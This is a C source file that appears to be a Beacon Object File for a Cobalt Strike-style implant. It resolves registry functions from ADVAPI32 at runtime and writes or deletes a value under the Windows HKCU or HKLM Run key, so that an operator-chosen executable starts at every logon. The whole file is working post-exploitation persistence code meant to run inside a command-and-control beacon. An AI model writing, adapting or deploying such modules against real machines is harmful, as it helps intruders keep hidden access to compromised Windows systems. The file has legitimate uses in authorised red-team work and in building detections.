#include <windows.h>
#include "beacon.h"

/* ------------------------------------------------------------------ */
/* DFR imports                                                        */
/* ------------------------------------------------------------------ */

DECLSPEC_IMPORT LONG WINAPI ADVAPI32$RegOpenKeyExW(HKEY, LPCWSTR, DWORD, REGSAM, PHKEY);
DECLSPEC_IMPORT LONG WINAPI ADVAPI32$RegSetValueExW(HKEY, LPCWSTR, DWORD, DWORD, const BYTE*, DWORD);
DECLSPEC_IMPORT LONG WINAPI ADVAPI32$RegDeleteValueW(HKEY, LPCWSTR);
DECLSPEC_IMPORT LONG WINAPI ADVAPI32$RegCloseKey(HKEY);

/* ------------------------------------------------------------------ */
/* Constants                                                          */
/* ------------------------------------------------------------------ */

#define ACTION_CREATE 0
#define ACTION_REMOVE 1

#define HIVE_HKCU 0
#define HIVE_HKLM 1

static const wchar_t RUN_KEY_PATH[] = L"Software\\Microsoft\\Windows\\CurrentVersion\\Run";

/* ------------------------------------------------------------------ */
/* Entry point                                                        */
/* ------------------------------------------------------------------ */

void go(char* args, int len) {
    datap parser;
    int action;
    int hive;
    wchar_t* valueName = NULL;
    wchar_t* exePath   = NULL;
    int valueNameLen = 0;
    int exePathLen   = 0;

    HKEY hRoot;
    HKEY hKey = NULL;
    LONG status;
    const wchar_t* hiveName;

    BeaconDataParse(&parser, args, len);
    action    = BeaconDataInt(&parser);
    hive      = BeaconDataInt(&parser);
    valueName = (wchar_t*)BeaconDataExtract(&parser, &valueNameLen);
    exePath   = (wchar_t*)BeaconDataExtract(&parser, &exePathLen);

    /* Validate arguments */
    if (!valueName || valueNameLen <= 1) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Usage: runkey <action:0=create,1=remove> <hive:0=HKCU,1=HKLM> <value_name> [exe_path]");
        return;
    }

    if (action == ACTION_CREATE && (!exePath || exePathLen <= 1)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Create action requires an executable path");
        return;
    }

    /* Select root hive */
    if (hive == HIVE_HKLM) {
        hRoot = HKEY_LOCAL_MACHINE;
        hiveName = L"HKLM";
    } else {
        hRoot = HKEY_CURRENT_USER;
        hiveName = L"HKCU";
    }

    /* Open the Run key */
    status = ADVAPI32$RegOpenKeyExW(hRoot, RUN_KEY_PATH, 0, KEY_SET_VALUE, &hKey);
    if (status != ERROR_SUCCESS) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Failed to open %S\\%S: %d", hiveName, RUN_KEY_PATH, status);
        return;
    }

    if (action == ACTION_CREATE) {
        /* Create: set the registry value */
        DWORD cbData = (DWORD)((exePathLen) & ~1);  /* exePathLen from BeaconDataExtract includes null */
        status = ADVAPI32$RegSetValueExW(hKey, valueName, 0, REG_SZ, (const BYTE*)exePath, cbData);
        if (status == ERROR_SUCCESS) {
            BeaconPrintf(CALLBACK_OUTPUT, "[+] Created Run key value:");
            BeaconPrintf(CALLBACK_OUTPUT, "    %S\\%S\\%S = %S", hiveName, RUN_KEY_PATH, valueName, exePath);
        } else {
            BeaconPrintf(CALLBACK_ERROR, "[-] Failed to set value '%S': %d", valueName, status);
        }
    } else if (action == ACTION_REMOVE) {
        /* Remove: delete the registry value */
        status = ADVAPI32$RegDeleteValueW(hKey, valueName);
        if (status == ERROR_SUCCESS) {
            BeaconPrintf(CALLBACK_OUTPUT, "[+] Removed Run key value:");
            BeaconPrintf(CALLBACK_OUTPUT, "    %S\\%S\\%S", hiveName, RUN_KEY_PATH, valueName);
        } else if (status == ERROR_FILE_NOT_FOUND) {
            BeaconPrintf(CALLBACK_ERROR, "[-] Value '%S' not found in %S\\%S", valueName, hiveName, RUN_KEY_PATH);
        } else {
            BeaconPrintf(CALLBACK_ERROR, "[-] Failed to delete value '%S': %d", valueName, status);
        }
    } else {
        BeaconPrintf(CALLBACK_ERROR, "[-] Invalid action: %d (use 0=create, 1=remove)", action);
    }

    ADVAPI32$RegCloseKey(hKey);
}
